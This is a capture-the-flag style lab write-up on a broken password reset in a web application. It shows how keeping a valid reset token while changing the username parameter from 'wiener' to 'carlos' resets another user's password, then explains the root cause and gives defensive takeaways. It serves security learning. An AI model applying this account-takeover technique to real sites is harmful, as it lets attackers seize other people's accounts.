
## Lab Objective

Exploit a broken password reset mechanism to reset another user's password.

---

# Initial Discovery

Found a **Forgot Password** functionality:

```text
Forgot password → Send reset link via email
```

The reset link is sent to the user's registered email.

---

# Password Reset Request

Endpoint:

```http
POST /forgot-password HTTP/2
```

Normal request:

```text
username=wiener
```

---

# Username Manipulation

Changed:

```text
username=wiener
```

to:

```text
username=carlos
```

Observation:

The application generates a password reset process for the supplied username.

This indicates that the username parameter is trusted without proper authorization checks.

---

# Session Handling Observation

Cookie:

```http
Cookie: session=<session>
```

When the session cookie was removed, the application still allowed sending a password reset email.

This indicates the password reset request does not properly verify the user session.

---

# Password Reset Token

Found reset request:

```http
POST /forgot-password?temp-forgot-password-token=<token>
```

Parameters:

```text
temp-forgot-password-token=<token>
username=wiener
new-password-1=peter
new-password-2=peter
```

---

# Exploitation

Changed:

```text
username=wiener
```

to:

```text
username=carlos
```

while keeping the same reset token.

Result:

The password of `carlos` was changed successfully.

---

# Vulnerability Explanation

The application binds the password reset token incorrectly.

The reset token should be linked to:

```text
Specific user + specific reset request
```

but the application allows:

```text
Valid token + modified username
```

This allows an attacker who obtains a valid reset token to reset another user's password by changing the username parameter.

---

# Root Cause

- User-controlled `username` parameter is trusted during password reset.
    
- Reset token is not properly tied to the original account.
    
- Missing authorization validation during password reset.
    

---

# Impact

An attacker can:

1. Request a valid password reset token.
    
2. Modify the username parameter.
    
3. Set a new password for another user.
    
4. Take over the victim's account.
    

---

# Key Takeaways

- Password reset tokens must be bound to the correct user account.
    
- Never trust user-controlled identifiers during sensitive actions.
    
- Authorization checks are required even during password recovery flows.
    
- A valid reset token should only work for the account that requested it.